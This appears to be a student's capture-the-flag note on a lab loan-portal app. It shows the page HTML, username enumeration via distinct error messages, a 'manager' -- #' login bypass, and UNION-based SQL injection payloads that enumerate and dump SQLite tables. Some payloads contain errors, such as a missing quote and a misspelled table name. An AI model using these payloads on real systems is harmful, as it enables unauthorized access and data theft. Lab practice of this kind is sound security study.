# http://mt3.chal.deti:8078
## CWEs: CWE-89, CWE-204

s30@s30:~/Desktop$ curl -si http://mt3.chal.deti:8078 
HTTP/1.1 200 OK
Server: gunicorn
Date: Fri, 13 Nov 2026 14:23:59 GMT
Connection: close
Content-Type: text/html; charset=utf-8
Content-Length: 1398

<!doctype html>
<html lang="en">
<head>
<meta charset="utf-8">
<meta name="viewport" content="width=device-width, initial-scale=1">
<title>Sign in �� Dinastia Loans</title>
<link rel="stylesheet" href="/static/theme.css">
<link rel="icon" href="/static/favicon.svg">
</head>
<body>
<header class="topbar">
  <a class="brand" href="/"><span class="brand-mark">DL</span> Dinastia <em>Loans</em></a>
  <span class="topbar-clock" id="utc-clock" aria-hidden="true"></span>
</header>
<nav class="sidebar">
  <a href="/" class="active">Overview</a>
  <a href="/loans" class="">Loan search</a>
  <a href="/manager" class="">Approvals �� manager</a>
  <div class="sidebar-footer">
    <span class="sidebar-user">Staff credit union</span>
  </div>
</nav>
<main class="content">

<div class="page-head">
  <p class="eyebrow">staff credit union</p>
  <h1>Sign in to <em>Loans</em></h1>
  <p class="lede">Fleet and facility financing for Dinastia Logistics staff.
  Account issues go to the programme office ��� the desk does not reset
  passwords.</p>
</div>
<div class="card login-card">
  
  <form method="post" action="/login">
    <label>Account<br><input name="username" autocomplete="off"></label>
    <label>Password<br><input type="password" name="password"></label>
    <button class="btn" type="submit">Sign in</button>
  </form>
</div>

</main>
<script src="/static/app.js"></script>
</body>


if i do aaaa:aaaaa i get invalide user

if i do manager:aaaa i get bad password

so i do manager' -- # and i get in :)

on loan search:
aa' UNION SELECT 1, 'AAA', 'BBB', 'CCC'  -- #
![union](../screenshots/mt3-union-4-columns.png)

aa UNION SELECT 1,'i',group_concat(name),'t' FROM sqlite_master WHERE type='table' -- #
aa' UNION SELECT 1,'AAA',replace(sql,char(10),'%20'),'CCC'  FROM sqli_master WHERE name='vault' -- #

I KNOW I NEED TO DO UNION LADDER TO GET THE FLAG
